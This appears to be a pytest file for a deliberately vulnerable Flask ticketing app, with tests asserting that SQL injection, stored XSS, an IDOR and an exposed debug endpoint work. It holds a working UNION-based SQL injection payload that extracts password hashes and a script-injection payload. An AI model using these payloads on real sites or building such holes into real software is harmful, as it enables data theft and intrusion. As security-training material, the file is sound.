import pytest
from app import create_app
from app.config import Config
import tempfile
import os
import json

class TestConfig(Config):
    TESTING = True
    DEBUG = True

@pytest.fixture
def client():
    db_fd, db_path = tempfile.mkstemp()
    TestConfig.DATABASE_PATH = db_path
    app = create_app(TestConfig)

    with app.test_client() as client:
        yield client

    os.close(db_fd)
    if os.path.exists(db_path):
        os.unlink(db_path)

def test_vuln01_sql_injection(client):
    """
    VULN-01 (OWASP A03:2021 Injection):
    Verify that SQL injection payload can be executed via the search endpoint.
    Payload: ' UNION SELECT id, username, email, role, department, password_hash FROM users--
    """
    sqli_payload = "' UNION SELECT id, username, email, role, department, password_hash FROM users--"
    resp = client.get(f'/api/v1/tickets/search?q={sqli_payload}')
    assert resp.status_code == 200
    data = json.loads(resp.data)
    # Verify user data was extracted via UNION injection
    titles = [item['title'] for item in data['results']]
    assert "admin" in titles or "alice" in titles

def test_vuln02_stored_xss(client):
    """
    VULN-02 (OWASP A03:2021 Injection - Stored Script):
    Verify that an unescaped JavaScript payload submitted in a comment is stored
    and rendered literally with | safe in the HTML response.
    """
    client.post('/login', data={'username': 'alice', 'password': 'AliceSecure#1'}, follow_redirects=True)

    xss_payload = "<script>alert('VULNERABLE_STORED_XSS_DEMO');</script>"
    comment_resp = client.post('/tickets/1/comment', data={'comment': xss_payload}, follow_redirects=True)
    assert comment_resp.status_code == 200
    # Payload must be rendered raw without escaping
    assert b"<script>alert('VULNERABLE_STORED_XSS_DEMO');</script>" in comment_resp.data

def test_vuln03_idor_broken_access_control(client):
    """
    VULN-03 (OWASP A01:2021 Broken Access Control - IDOR):
    Verify that an unauthenticated or unauthorized client can directly query another user's sensitive ticket.
    Ticket #1 belongs to user Alice; Carol or public client accesses it directly via API.
    """
    # Query ticket #1 directly without session authentication
    resp = client.get('/api/v1/tickets/1')
    assert resp.status_code == 200
    data = json.loads(resp.data)
    assert 'ticket' in data
    assert data['ticket']['id'] == 1
    # Verify sensitive VPN IP address is exposed
    assert "10.240.12.88" in data['ticket']['description']

def test_vuln04_security_misconfiguration_debug_endpoint(client):
    """
    VULN-04 (OWASP A05:2021 Security Misconfiguration):
    Verify that the unauthenticated diagnostic debug endpoint exposes internal configuration and keys.
    """
    resp = client.get('/api/v1/system/debug')
    assert resp.status_code == 200
    data = json.loads(resp.data)
    assert "internal_api_key" in data
    assert "database_path" in data
    assert data["debug_mode"] is True
